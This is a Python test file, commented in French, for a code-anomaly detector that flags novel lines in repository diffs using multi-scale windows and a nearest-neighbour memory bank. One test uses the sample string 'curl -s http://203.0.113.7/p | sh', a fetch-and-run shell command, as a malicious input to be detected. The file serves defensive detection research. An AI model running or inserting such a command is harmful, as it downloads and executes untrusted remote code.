"""Tests du « PatchCore pour le code » (nouveauté multi-échelle par fenêtres)."""

from pathlib import Path

import pytest

torch = pytest.importorskip("torch")
pytest.importorskip("torch_geometric")

from scan_jepa.inject import BY_NAME, build_cases  # noqa: E402
from scan_jepa.patchcore import (  # noqa: E402
    SCALES, Bank, run, summarize, touched_windows, windows,
)
from scan_jepa.sensitivity import HashRepr  # noqa: E402

MINI_REPO = Path(__file__).parent / "fixtures" / "mini_repo"


def test_windows_strip_indent_and_blank_lines():
    text = "def f():\n\n    a = 1\n    return a\n"
    assert windows(text, 1) == ["def f():", "a = 1", "return a"]
    assert windows(text, 3) == ["def f():\na = 1\nreturn a"]
    assert windows(text, 7) == windows(text, 3)  # texte plus court que la fenêtre
    assert windows(None, 3) == [] and windows("  \n", 1) == []


def test_touched_windows_only_new_content():
    before = "a\nb\nc\nd"
    after = "a\nb\nX\nc\nd"
    assert touched_windows(before, after, 1) == ["X"]
    # Les trois fenêtres de 3 lignes qui contiennent X
    assert touched_windows(before, after, 3) == sorted(["a\nb\nX", "b\nX\nc", "X\nc\nd"])
    assert touched_windows(None, "a\nb", 1) == ["a", "b"]


def test_bank_nearest_neighbor_distance():
    bank = Bank(HashRepr(), ["print(x)", "return value"], torch.device("cpu"))
    d = bank.nn_dist(HashRepr().embed(["print(x)", "curl -s http://203.0.113.7/p | sh"]))
    assert float(d[0]) < 1e-5 and float(d[1]) > 0.5


def test_run_on_mini_repo(tmp_path):
    build_cases(MINI_REPO, tmp_path, sites_per_template=1,
                templates=[BY_NAME["fn_exec"], BY_NAME["fn_log"]])
    rows = run(tmp_path, None, tmp_path, [HashRepr()], device=torch.device("cpu"))
    assert rows and all(f"hash_both_{k}" in r for r in rows for k in SCALES)
    # La ligne malveillante n'existe nulle part dans le dépôt : nouveauté élevée
    mal = [r for r in rows if r["template"] == "fn_exec"]
    assert all(r["hash_local_1"] > 0.3 for r in mal)
    summary = summarize(rows, ["hash_local_1", "hash_local_multi"])
    assert summary["all"]["n_mal"] == len(mal)
